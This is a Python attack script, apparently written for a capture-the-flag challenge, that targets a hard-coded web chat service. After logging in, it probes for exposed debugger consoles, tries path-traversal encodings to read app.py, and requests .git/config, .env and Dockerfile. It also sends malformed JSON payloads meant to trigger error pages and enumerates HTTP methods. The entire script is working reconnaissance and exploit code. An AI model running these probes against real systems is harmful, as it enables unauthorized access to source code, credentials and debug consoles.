import sys, json, time
sys.path.insert(0, ".")
from client import Client

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://110.42.47.164:32002"

def mk():
    c = Client(BASE)
    st, html = c.text("/login"); c.grab_csrf(html)
    c.post("/login", data={"csrf": c.csrf, "api_key": "sk-isctf-test-0000000000000000"},
           headers={"X-CSRF-Token": c.csrf})
    st, html = c.text("/"); c.grab_csrf(html)
    return c

c = mk()

print("=== source / debugger leak attempts ===")
PATHS = [
    "/console", "/console?__debugger__=yes", "/__debugger__", "/debugger",
    "/static/../app.py", "/static/..%2fapp.py", "/static/%2e%2e/app.py",
    "/static/js/../../app.py", "/app.py", "/main.py", "/wsgi.py",
    "/app/__init__.py", "/src/app.py", "/instance/config.py",
    "/.git/config", "/.env", "/requirements.txt", "/Dockerfile",
    "/static/style.css", "/static/js/chat.js.bak", "/static/js/chat.js~",
    "/static/js/", "/static/", "/static/img/",
]
for p in PATHS:
    try:
        st, hh, b = c.req(p)
    except Exception as e:
        print("%-32s EXC %s" % (p, e)); continue
    snip = b.decode("utf-8", "replace")[:80].replace("\n", " ")
    print("%-32s st=%-4s len=%-6s %s" % (p, st, len(b), snip))

print("\n=== try to trigger 500 (debugger) ===")
TRIG = [
    ("deep nesting", '{"message":' + "[" * 200 + "]" * 200 + "}"),
    ("huge message", json.dumps({"message": "A" * 3000})),
    ("bad unicode", '{"message":"\\uDC00"}'),
]
for tag, body in TRIG:
    st, hh, b = c.req("/api/chat", raw=body.encode("utf-8", "surrogatepass"),
                      headers={"X-CSRF-Token": c.csrf, "Referer": BASE + "/",
                               "Content-Type": "application/json"})
    print("%-14s st=%-4s %s" % (tag, st, b.decode("utf-8", "replace")[:200].replace("\n", " ")))
    time.sleep(0.8)

print("\n=== OPTIONS / methods ===")
for p in ["/api/chat", "/api/test_key", "/logout", "/healthz"]:
    st, hh, b = c.req(p, method="OPTIONS")
    print("%-14s OPTIONS st=%-4s allow=%s %s" % (p, st, hh.get("allow", ""), b.decode()[:60]))
for p in ["/healthz", "/login", "/help"]:
    st, hh, b = c.req(p, method="POST", raw=b"a=1",
                      headers={"Content-Type": "application/x-www-form-urlencoded"})
    print("%-14s POST st=%-4s %s" % (p, st, b.decode("utf-8", "replace")[:80].replace("\n", " ")))
